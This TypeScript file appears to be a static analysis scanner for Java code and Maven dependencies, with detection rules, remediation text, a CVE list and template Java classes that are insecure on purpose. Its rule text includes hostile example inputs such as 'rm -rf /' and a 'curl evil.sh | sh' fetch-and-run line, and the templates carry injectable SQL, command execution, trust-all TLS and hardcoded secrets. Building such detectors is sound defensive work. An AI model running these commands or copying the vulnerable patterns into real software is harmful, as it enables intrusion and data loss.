import type { Severity } from "./types";

export interface RawFinding {
  ruleId: string; title: string; severity: Severity; cwe: string; owasp: string;
  file: string; line: number; snippet: string; description: string; attackVector: string;
  impact: string; remediation: string; fixExample: string;
}
interface Rule {
  id: string; title: string; severity: Severity; cwe: string; owasp: string;
  patterns: RegExp[]; requires?: RegExp; // requires: file-level context that must exist
  description: string; attackVector: string; impact: string; remediation: string; fixExample: string;
}

export const SAST_RULES: Rule[] = [
  { id: "JAVA-SQLI-001", title: "SQL Injection via string concatenation", severity: "Critical", cwe: "CWE-89", owasp: "A03 Injection",
    patterns: [/\.(executeQuery|executeUpdate|execute|addBatch)\s*\(\s*("[^"]*"\s*\+|[a-zA-Z_]\w*\s*\+\s*")/, /"\s*(SELECT|INSERT|UPDATE|DELETE)\b[^"]*"\s*\+\s*\w+/i, /\.append\s*\(\s*\w+\s*\)/],
    requires: /\b(Statement|StringBuilder|createStatement|executeQuery|prepareStatement)\b/,
    description: "A SQL statement is built by concatenating untrusted data and executed directly.",
    attackVector: "Attacker supplies input like ' OR '1'='1 -- to alter query logic.",
    impact: "Full database read/write, authentication bypass, data exfiltration.",
    remediation: "Use PreparedStatement with bound parameters; never concatenate input into SQL.",
    fixExample: `PreparedStatement ps = conn.prepareStatement("SELECT * FROM users WHERE name = ?");\nps.setString(1, username);\nResultSet rs = ps.executeQuery();` },
  { id: "JAVA-SQLI-002", title: "PreparedStatement built from concatenated SQL", severity: "High", cwe: "CWE-89", owasp: "A03 Injection",
    patterns: [/prepareStatement\s*\(\s*("[^"]*"\s*\+|\w+\s*\+)/],
    description: "prepareStatement is used, but the SQL string itself is concatenated, defeating parameterization.",
    attackVector: "Injected input becomes part of the precompiled query text.",
    impact: "Same as classic SQL injection.", remediation: "Use '?' placeholders and setX() binders for every dynamic value.",
    fixExample: `PreparedStatement ps = conn.prepareStatement("SELECT * FROM orders WHERE id = ?");\nps.setInt(1, id);` },
  { id: "JAVA-CMDI-001", title: "OS Command Injection", severity: "Critical", cwe: "CWE-78", owasp: "A03 Injection",
    patterns: [/Runtime\.getRuntime\(\)\.exec\s*\(\s*(?!"[^"]*"\s*\))/, /new\s+ProcessBuilder\s*\([^)]*(\+|\w+\s*\))/],
    description: "A system command is executed with data that may be attacker-controlled.",
    attackVector: "Input like `; rm -rf /` or `&& curl evil.sh | sh` is appended to the command.",
    impact: "Remote code execution on the server host.", remediation: "Avoid shell commands; if required, use a fixed command with an allowlisted argument array.",
    fixExample: `if (!host.matches("^[a-zA-Z0-9.-]+$")) throw new IllegalArgumentException();\nnew ProcessBuilder("ping", "-c", "1", host).start();` },
  { id: "JAVA-SECRET-001", title: "Hardcoded secret or credential", severity: "High", cwe: "CWE-798", owasp: "A07 Identification & Auth Failures",
    patterns: [/(password|passwd|pwd|secret|api[_-]?key|apikey|token|jwt[_-]?secret|signingkey)\w*\s*=\s*"[^"]{4,}"/i, /AKIA[0-9A-Z]{16}/, /-----BEGIN (RSA |EC )?PRIVATE KEY-----/, /getConnection\s*\([^,]+,\s*"[^"]+"\s*,\s*"[^"]+"\s*\)/],
    description: "Credentials or cryptographic keys are embedded in source code.",
    attackVector: "Anyone with access to the repository, build artifacts or decompiled JAR obtains the secret.",
    impact: "Account takeover, cloud resource compromise, forged tokens.", remediation: "Load secrets from a vault or environment variables at runtime and rotate exposed keys.",
    fixExample: `String dbPassword = System.getenv("DB_PASSWORD");` },
  { id: "JAVA-CRYPTO-001", title: "Weak hash algorithm (MD5/SHA-1)", severity: "Medium", cwe: "CWE-328", owasp: "A02 Cryptographic Failures",
    patterns: [/MessageDigest\.getInstance\s*\(\s*"(MD5|SHA-?1|MD2)"/i, /DigestUtils\.(md5|sha1)/],
    description: "A broken hash function is used; collisions and fast brute force are practical.",
    attackVector: "Offline cracking of password hashes or collision forgery.", impact: "Credential compromise, integrity bypass.",
    remediation: "Use SHA-256+ for integrity and bcrypt/Argon2/PBKDF2 for passwords.",
    fixExample: `MessageDigest md = MessageDigest.getInstance("SHA-256");\n// passwords: new BCryptPasswordEncoder().encode(raw)` },
  { id: "JAVA-CRYPTO-002", title: "Insecure cipher (DES / ECB mode)", severity: "High", cwe: "CWE-327", owasp: "A02 Cryptographic Failures",
    patterns: [/Cipher\.getInstance\s*\(\s*"(DES|DESede|RC4|Blowfish)[^"]*"/i, /Cipher\.getInstance\s*\(\s*"[^"]*\/ECB\/[^"]*"/i, /Cipher\.getInstance\s*\(\s*"AES"\s*\)/],
    description: "A deprecated cipher or ECB mode leaks plaintext patterns and is brute-forceable.",
    attackVector: "Ciphertext analysis reveals repeated blocks; DES keys are brute-forced.", impact: "Confidentiality loss of encrypted data.",
    remediation: "Use AES/GCM/NoPadding with a random 12-byte IV per message.",
    fixExample: `Cipher c = Cipher.getInstance("AES/GCM/NoPadding");\nc.init(Cipher.ENCRYPT_MODE, key, new GCMParameterSpec(128, iv));` },
  { id: "JAVA-RAND-001", title: "Insecure randomness in security context", severity: "Medium", cwe: "CWE-330", owasp: "A02 Cryptographic Failures",
    patterns: [/new\s+(java\.util\.)?Random\s*\(/, /Math\.random\s*\(/],
    requires: /(token|session|password|otp|nonce|salt|key|secret|reset)/i,
    description: "java.util.Random is predictable and must not generate tokens, keys or OTPs.",
    attackVector: "Observing a few outputs allows predicting future tokens.", impact: "Session hijacking, password reset takeover.",
    remediation: "Use java.security.SecureRandom.", fixExample: `SecureRandom rnd = new SecureRandom();\nbyte[] token = new byte[32]; rnd.nextBytes(token);` },
  { id: "JAVA-DESER-001", title: "Unsafe deserialization", severity: "Critical", cwe: "CWE-502", owasp: "A08 Software & Data Integrity Failures",
    patterns: [/\.readObject\s*\(\s*\)/, /new\s+XMLDecoder\s*\(/, /\.readUnshared\s*\(/],
    requires: /(ObjectInputStream|XMLDecoder)/,
    description: "Untrusted bytes are deserialized into Java objects, enabling gadget chains.",
    attackVector: "Attacker sends a ysoserial payload (e.g. CommonsCollections) in the request body.", impact: "Remote code execution.",
    remediation: "Avoid native serialization; use JSON with strict schemas or an ObjectInputFilter allowlist.",
    fixExample: `ObjectInputStream ois = new ObjectInputStream(in);\nois.setObjectInputFilter(ObjectInputFilter.Config.createFilter("com.acme.dto.*;!*"));` },
  { id: "JAVA-PATH-001", title: "Path traversal", severity: "High", cwe: "CWE-22", owasp: "A01 Broken Access Control",
    patterns: [/new\s+File\s*\(\s*\w+\s*,\s*\w+\s*\)/, /new\s+File(InputStream|Reader)?\s*\([^)"]*\+\s*\w+/, /Paths\.get\s*\([^)]*\+\s*\w+/],
    description: "A file path is built from user input without canonicalization checks.",
    attackVector: "Input like ../../etc/passwd escapes the intended directory.", impact: "Arbitrary file read/write.",
    remediation: "Resolve the canonical path and verify it starts with the allowed base directory.",
    fixExample: `File f = new File(baseDir, name).getCanonicalFile();\nif (!f.toPath().startsWith(baseDir.getCanonicalFile().toPath())) throw new SecurityException();` },
  { id: "JAVA-XSS-001", title: "Reflected Cross-Site Scripting", severity: "High", cwe: "CWE-79", owasp: "A03 Injection",
    patterns: [/getWriter\(\)\.(print|println|write)\s*\([^)]*(getParameter|\+\s*\w+)/, /out\.(print|println|write)\s*\([^)]*getParameter/, /<%=\s*request\.getParameter/],
    description: "Request data is written to the HTML response without output encoding.",
    attackVector: "Victim opens a crafted link containing <script> payload.", impact: "Session theft, account takeover, phishing.",
    remediation: "HTML-encode output (OWASP Java Encoder) or use auto-escaping templates.",
    fixExample: `response.getWriter().print(Encode.forHtml(request.getParameter("q")));` },
  { id: "JAVA-TLS-001", title: "TrustManager accepts all certificates", severity: "Critical", cwe: "CWE-295", owasp: "A02 Cryptographic Failures",
    patterns: [/checkServerTrusted\s*\([^)]*\)\s*(throws\s+\w+\s*)?\{\s*\}/, /getAcceptedIssuers\s*\(\s*\)\s*\{\s*return\s+(null|new\s+X509Certificate\[0\])/],
    description: "Certificate validation is disabled, allowing man-in-the-middle attacks.",
    attackVector: "Attacker on the network presents a self-signed certificate.", impact: "Interception and tampering of all TLS traffic.",
    remediation: "Use the default TrustManager; pin certificates if needed.", fixExample: `SSLContext ctx = SSLContext.getInstance("TLSv1.3");\nctx.init(null, null, null); // default trust store` },
  { id: "JAVA-TLS-002", title: "HostnameVerifier allows all hosts", severity: "High", cwe: "CWE-297", owasp: "A07 Identification & Auth Failures",
    patterns: [/verify\s*\(\s*String\s+\w+\s*,\s*SSLSession\s+\w+\s*\)\s*\{\s*return\s+true/, /\(\s*\w+\s*,\s*\w+\s*\)\s*->\s*true/, /NoopHostnameVerifier|ALLOW_ALL_HOSTNAME_VERIFIER/],
    description: "Hostname verification is disabled.", attackVector: "Any valid cert for any domain is accepted.", impact: "MITM attacks.",
    remediation: "Remove the custom verifier and use the default.", fixExample: `// Do not call setHostnameVerifier; rely on HttpsURLConnection defaults.` },
  { id: "JAVA-INFO-001", title: "Sensitive information exposure", severity: "Low", cwe: "CWE-209", owasp: "A09 Logging & Monitoring Failures",
    patterns: [/\.printStackTrace\s*\(\s*\)/, /System\.out\.println\s*\([^)]*(password|token|secret|ssn|card)/i, /log(ger)?\.(info|debug)\s*\([^)]*(password|token|secret)/i],
    description: "Stack traces or sensitive values are written to output/logs.", attackVector: "Attacker triggers errors or reads logs.",
    impact: "Leakage of internals and credentials aiding further attacks.", remediation: "Log a generic message with a correlation ID; never log secrets.",
    fixExample: `log.error("Login failed id={}", correlationId, e); // no credentials` },
];

// Lexical pass: blank out comments (keep line numbers) so commented code isn't flagged.
export function stripComments(src: string): string {
  return src.replace(/\/\*[\s\S]*?\*\//g, (m) => m.replace(/[^\n]/g, " ")).replace(/(^|[^:"])\/\/.*$/gm, "$1");
}

export function scanJava(file: string, source: string, disabled: string[] = []): RawFinding[] {
  const clean = stripComments(source);
  const lines = clean.split("\n");
  const orig = source.split("\n");
  const out: RawFinding[] = [];
  for (const r of SAST_RULES) {
    if (disabled.includes(r.id)) continue;
    if (r.requires && !r.requires.test(clean)) continue;
    const hit = new Set<number>();
    lines.forEach((l, i) => {
      if (hit.has(i)) return;
      if (r.patterns.some((p) => p.test(l))) {
        hit.add(i);
        out.push({ ruleId: r.id, title: r.title, severity: r.severity, cwe: r.cwe, owasp: r.owasp, file, line: i + 1,
          snippet: orig.slice(Math.max(0, i - 2), i + 3).join("\n"), description: r.description, attackVector: r.attackVector,
          impact: r.impact, remediation: r.remediation, fixExample: r.fixExample });
      }
    });
  }
  return out.sort((a, b) => a.line - b.line);
}

// --- Dependency audit (pom.xml) ---
interface Cve { group: string; artifact: string; below: string; cve: string; title: string; severity: Severity; fixed: string }
export const KNOWN_CVES: Cve[] = [
  { group: "org.apache.logging.log4j", artifact: "log4j-core", below: "2.17.1", cve: "CVE-2021-44228", title: "Log4Shell JNDI remote code execution", severity: "Critical", fixed: "2.17.1" },
  { group: "org.springframework", artifact: "spring-beans", below: "5.3.18", cve: "CVE-2022-22965", title: "Spring4Shell data binding RCE", severity: "Critical", fixed: "5.3.18" },
  { group: "org.springframework", artifact: "spring-webmvc", below: "5.3.18", cve: "CVE-2022-22965", title: "Spring4Shell data binding RCE", severity: "Critical", fixed: "5.3.18" },
  { group: "com.fasterxml.jackson.core", artifact: "jackson-databind", below: "2.9.9.1", cve: "CVE-2019-12384", title: "Jackson polymorphic deserialization RCE", severity: "High", fixed: "2.9.9.1" },
  { group: "org.apache.commons", artifact: "commons-text", below: "1.10.0", cve: "CVE-2022-42889", title: "Text4Shell string interpolation RCE", severity: "Critical", fixed: "1.10.0" },
  { group: "commons-collections", artifact: "commons-collections", below: "3.2.2", cve: "CVE-2015-7501", title: "InvokerTransformer deserialization RCE", severity: "Critical", fixed: "3.2.2" },
];
export function cmpVersion(a: string, b: string): number {
  const pa = a.split(/[.\-]/).map((x) => parseInt(x, 10) || 0), pb = b.split(/[.\-]/).map((x) => parseInt(x, 10) || 0);
  for (let i = 0; i < Math.max(pa.length, pb.length); i++) { const d = (pa[i] ?? 0) - (pb[i] ?? 0); if (d) return d; }
  return 0;
}
export function auditPom(file: string, xml: string): RawFinding[] {
  const props: Record<string, string> = {};
  xml.replace(/<properties>([\s\S]*?)<\/properties>/, (_, b: string) => { b.replace(/<([\w.\-]+)>([^<]+)<\/\1>/g, (_m, k: string, v: string) => { props[k] = v.trim(); return ""; }); return ""; });
  const out: RawFinding[] = [];
  const re = /<dependency>([\s\S]*?)<\/dependency>/g;
  let m: RegExpExecArray | null;
  while ((m = re.exec(xml))) {
    const block = m[1] ?? "";
    const g = /<groupId>([^<]+)/.exec(block)?.[1]?.trim(); const a = /<artifactId>([^<]+)/.exec(block)?.[1]?.trim();
    let v = /<version>([^<]+)/.exec(block)?.[1]?.trim();
    if (v?.startsWith("${")) v = props[v.slice(2, -1)];
    if (!g || !a || !v) continue;
    const line = xml.slice(0, m.index).split("\n").length;
    for (const c of KNOWN_CVES) if (c.group === g && c.artifact === a && cmpVersion(v, c.below) < 0)
      out.push({ ruleId: "DEP-CVE", title: `${c.title} (${c.cve})`, severity: c.severity, cwe: "CWE-1395", owasp: "A06 Vulnerable & Outdated Components",
        file, line, snippet: `${g}:${a}:${v}`, description: `${a} ${v} is affected by ${c.cve}.`, attackVector: "Publicly known exploit targets this library version.",
        impact: "Remote code execution / system compromise depending on usage.", remediation: `Upgrade ${a} to ${c.fixed} or later.`,
        fixExample: `<dependency>\n  <groupId>${g}</groupId>\n  <artifactId>${a}</artifactId>\n  <version>${c.fixed}</version>\n</dependency>` });
  }
  return out;
}

export const TEMPLATES: Record<string, string> = {
  "SQL Injection": `import java.sql.*;
import javax.servlet.http.*;

public class UserDao {
    public ResultSet findUser(Connection conn, HttpServletRequest request) throws SQLException {
        String username = request.getParameter("username");
        Statement stmt = conn.createStatement();
        String query = "SELECT * FROM users WHERE name = '" + username + "'";
        return stmt.executeQuery("SELECT * FROM users WHERE name = '" + username + "'");
    }

    public void search(Connection conn, String term) throws SQLException {
        PreparedStatement ps = conn.prepareStatement("SELECT * FROM items WHERE title LIKE '%" + term + "%'");
        ps.executeQuery();
    }
}`,
  "Command Injection": `import javax.servlet.http.*;

public class PingServlet extends HttpServlet {
    protected void doGet(HttpServletRequest req, HttpServletResponse resp) throws java.io.IOException {
        String host = req.getParameter("host");
        Process p = Runtime.getRuntime().exec("ping -c 1 " + host);
        ProcessBuilder pb = new ProcessBuilder("sh", "-c", "nslookup " + host);
        pb.start();
    }
}`,
  "Hardcoded Secret": `public class Config {
    private static final String DB_PASSWORD = "SuperSecret123!";
    private static final String AWS_ACCESS_KEY = "AKIAIOSFODNN7EXAMPLE";
    private static final String JWT_SECRET = "my-jwt-signing-key-do-not-share";

    public java.sql.Connection connect() throws Exception {
        return java.sql.DriverManager.getConnection("jdbc:mysql://db/prod", "admin", "admin123");
    }
}`,
  "Insecure Crypto": `import java.security.*;
import javax.crypto.*;
import java.util.Random;

public class CryptoUtil {
    public byte[] hashPassword(String password) throws Exception {
        MessageDigest md = MessageDigest.getInstance("MD5");
        return md.digest(password.getBytes());
    }
    public Cipher legacy() throws Exception {
        return Cipher.getInstance("AES/ECB/PKCS5Padding");
    }
    public Cipher des() throws Exception { return Cipher.getInstance("DES"); }
    public String resetToken() {
        Random r = new Random();
        return Long.toHexString(r.nextLong());
    }
}`,
  "Unsafe Deserialization": `import java.io.*;
import java.beans.XMLDecoder;
import javax.servlet.http.*;

public class ImportServlet extends HttpServlet {
    protected void doPost(HttpServletRequest req, HttpServletResponse resp) throws IOException {
        try {
            ObjectInputStream ois = new ObjectInputStream(req.getInputStream());
            Object o = ois.readObject();
            XMLDecoder d = new XMLDecoder(req.getInputStream());
        } catch (Exception e) {
            e.printStackTrace();
        }
    }
}`,
  "Path Traversal & XSS": `import java.io.*;
import javax.servlet.http.*;

public class FileServlet extends HttpServlet {
    private File baseDir = new File("/var/data");
    protected void doGet(HttpServletRequest req, HttpServletResponse resp) throws IOException {
        String name = req.getParameter("file");
        File f = new File(baseDir, name);
        resp.getWriter().println("<h1>Results for " + req.getParameter("q") + "</h1>");
    }
}`,
  "Insecure TLS": `import javax.net.ssl.*;
import java.security.cert.X509Certificate;

public class TrustAll implements X509TrustManager {
    public void checkClientTrusted(X509Certificate[] c, String a) {}
    public void checkServerTrusted(X509Certificate[] c, String a) {}
    public X509Certificate[] getAcceptedIssuers() { return null; }

    public void disable() {
        HttpsURLConnection.setDefaultHostnameVerifier((h, s) -> true);
    }
}`,
};

export const SAMPLE_POM = `<project>
  <properties><spring.version>5.3.10</spring.version></properties>
  <dependencies>
    <dependency><groupId>org.apache.logging.log4j</groupId><artifactId>log4j-core</artifactId><version>2.14.1</version></dependency>
    <dependency><groupId>org.springframework</groupId><artifactId>spring-webmvc</artifactId><version>\${spring.version}</version></dependency>
    <dependency><groupId>com.fasterxml.jackson.core</groupId><artifactId>jackson-databind</artifactId><version>2.9.8</version></dependency>
    <dependency><groupId>org.apache.commons</groupId><artifactId>commons-text</artifactId><version>1.9</version></dependency>
  </dependencies>
</project>`;
